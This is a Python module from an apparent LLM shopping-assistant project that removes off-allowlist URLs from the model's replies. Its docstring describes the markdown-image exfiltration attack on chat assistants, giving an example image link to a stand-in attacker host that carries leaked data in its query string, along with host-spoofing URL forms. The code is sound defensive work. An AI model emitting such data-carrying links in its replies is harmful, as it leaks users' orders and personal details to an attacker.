"""D-LINK-SANITIZER (OWASP LLM02, LLM10): no URL leaves in a reply unless it is ours.

A chat UI that renders markdown fetches `![x](https://evil.example/p?d=<data>)` by
itself, with no click: whatever the model put in that URL (an order, a name, the
canary) reaches the attacker's server log. Links are the one-click version.

Runs on the final reply, after D-DUAL-LLM references are rendered and after
D-OUTPUT-GUARD, so text from documents and refund reasons is covered too.

- Markdown images: removed unless the host is allowlisted (the alt text stays).
- Markdown links, reference definitions, autolinks and bare URLs: off-allowlist
  ones lose the URL, the visible text stays.
- Host check uses the parsed hostname: `https://shopbot.example@evil.example` is
  evil.example, and `shopbot.example.evil.example` is not a subdomain of ours.

An image, or a URL carrying a query string, is the exfiltration shape: it also
raises an alert. Only the host is logged, never the query (it may hold the data).

The regexes give a readable result for the common shapes, but markdown has more ways
to spell a link than a regex can follow (brackets inside the alt text, `<...>`
targets with spaces, reference definitions inside lists or quotes, protocol-relative
`//host`). So the result is then parsed as CommonMark, the way a renderer would, and
if any image or link still points off the allowlist the reply fails closed: every
character that can open a link is escaped, and nothing renders as a link at all.
"""

import re
from dataclasses import dataclass, field
from urllib.parse import urlsplit

from markdown_it import MarkdownIt
from markdown_it.token import Token
from pydantic import BaseModel, ConfigDict, Field

from shopbot.defenses.registry import DefenseRegistry
from shopbot.session import Session

ID = "D-LINK-SANITIZER"

# Target: up to the closing parenthesis, allowing one level of nested parentheses,
# an optional "title" after a space.
_TARGET = r"<?((?:[^()\s<>]|\([^()\s]*\))+)>?(?:\s+(?:\"[^\"]*\"|'[^']*'))?"
_MD_IMAGE = re.compile(r"!\[([^\]]*)\]\(\s*" + _TARGET + r"\s*\)")
_MD_LINK = re.compile(r"\[([^\]]*)\]\(\s*" + _TARGET + r"\s*\)")
_REF_DEF = re.compile(r"^[ \t]*\[([^\]]+)\]:[ \t]*<?(\S+?)>?(?:[ \t]+.*)?$", re.MULTILINE)
_AUTOLINK = re.compile(r"<((?:https?:)?//[^\s<>]+)>", re.IGNORECASE)
_BARE = re.compile(
    r"(?:\bhttps?://|(?<![\w/@.])www\.|(?<![\w:/])//(?=[a-z0-9-]+\.[a-z0-9.-]))"
    r"(?:[^\s<>()\[\]\"']|\([^\s()]*\))+",
    re.IGNORECASE,
)
_TRAILING = ".,;:!?'\""
_PARSER = MarkdownIt("commonmark")
# Escaping these (and backslash itself, so an existing `\` cannot cancel the escape)
# leaves no way to open an image, link, reference definition or autolink.
_LINK_SYNTAX = re.compile(r"([\\\[\]<>])")


class LinkPolicy(BaseModel):
    model_config = ConfigDict(extra="forbid")

    allow_domains: list[str] = Field(default_factory=lambda: ["shopbot.example"])


@dataclass
class Result:
    text: str
    removed: list[str] = field(default_factory=list)  # hosts, for the audit log
    exfil_shaped: bool = False


def host_of(url: str) -> str:
    target = url if re.match(r"^[a-z][a-z0-9+.-]*:|^//", url, re.I) else "//" + url
    try:
        return (urlsplit(target).hostname or "").rstrip(".").lower()
    except ValueError:  # malformed (e.g. bad IPv6 brackets): treat as not ours
        return ""


def is_allowed(url: str, allow: list[str]) -> bool:
    if not re.match(r"^(?:https?:)?//|^www\.", url, re.I):
        return False  # mailto:, data:, relative paths and the like: no reason to emit them
    host = host_of(url)
    return bool(host) and any(host == a or host.endswith("." + a) for a in allow)


def rendered_targets(text: str) -> list[tuple[str, bool]]:
    """(url, is_image) for every image and link a CommonMark renderer would produce."""
    found: list[tuple[str, bool]] = []

    def walk(tokens: list[Token]) -> None:
        for t in tokens:
            if t.type == "image":
                found.append((str(t.attrGet("src") or ""), True))
            elif t.type == "link_open":
                found.append((str(t.attrGet("href") or ""), False))
            if t.children:
                walk(t.children)

    walk(_PARSER.parse(text))
    return found


def _escape_link_syntax(text: str) -> str:
    return _LINK_SYNTAX.sub(r"\\\1", text)


def sanitize(text: str, allow: list[str]) -> Result:
    allow = [a.lower().rstrip(".") for a in allow]
    result = Result(text)

    def drop(url: str, image: bool) -> None:
        result.removed.append(host_of(url) or "(no host)")
        if image or urlsplit(url).query:
            result.exfil_shaped = True

    def image(m: re.Match[str]) -> str:
        if is_allowed(m.group(2), allow):
            return m.group(0)
        drop(m.group(2), image=True)
        return f"[imagem removida: {m.group(1)}]" if m.group(1).strip() else "[imagem removida]"

    def link(m: re.Match[str]) -> str:
        if is_allowed(m.group(2), allow):
            return m.group(0)
        drop(m.group(2), image=False)
        return m.group(1)

    def ref_def(m: re.Match[str]) -> str:
        if is_allowed(m.group(2), allow):
            return m.group(0)
        drop(m.group(2), image=False)
        return ""

    def autolink(m: re.Match[str]) -> str:
        if is_allowed(m.group(1), allow):
            return m.group(0)
        drop(m.group(1), image=False)
        return "[link removido]"

    def bare(m: re.Match[str]) -> str:
        url = m.group(0).rstrip(_TRAILING)
        tail = m.group(0)[len(url) :]
        if is_allowed(url, allow):
            return m.group(0)
        drop(url, image=False)
        return "[link removido]" + tail

    text = _MD_IMAGE.sub(image, text)
    text = _MD_LINK.sub(link, text)
    text = _REF_DEF.sub(ref_def, text)
    text = _AUTOLINK.sub(autolink, text)

    def fail_closed(text: str) -> str:
        """Parse like a renderer; if any off-allowlist target is left, defang all links."""
        leftovers = [(u, img) for u, img in rendered_targets(text) if not is_allowed(u, allow)]
        if not leftovers:
            return text
        for url, img in leftovers:
            drop(url, image=img)
        text = _escape_link_syntax(text)
        assert not rendered_targets(text), "link syntax survived escaping"  # noqa: S101
        return text

    text = fail_closed(text)  # before _BARE, so it sees the markdown targets intact
    text = _BARE.sub(bare, text)  # plain-text URLs; allowed markdown targets pass unchanged
    result.text = fail_closed(text)
    return result


def is_active(defenses: DefenseRegistry, session: Session) -> bool:
    return defenses.is_active(ID, session.mode)


def policy(defenses: DefenseRegistry) -> LinkPolicy:
    return LinkPolicy(**defenses.params_for(ID))
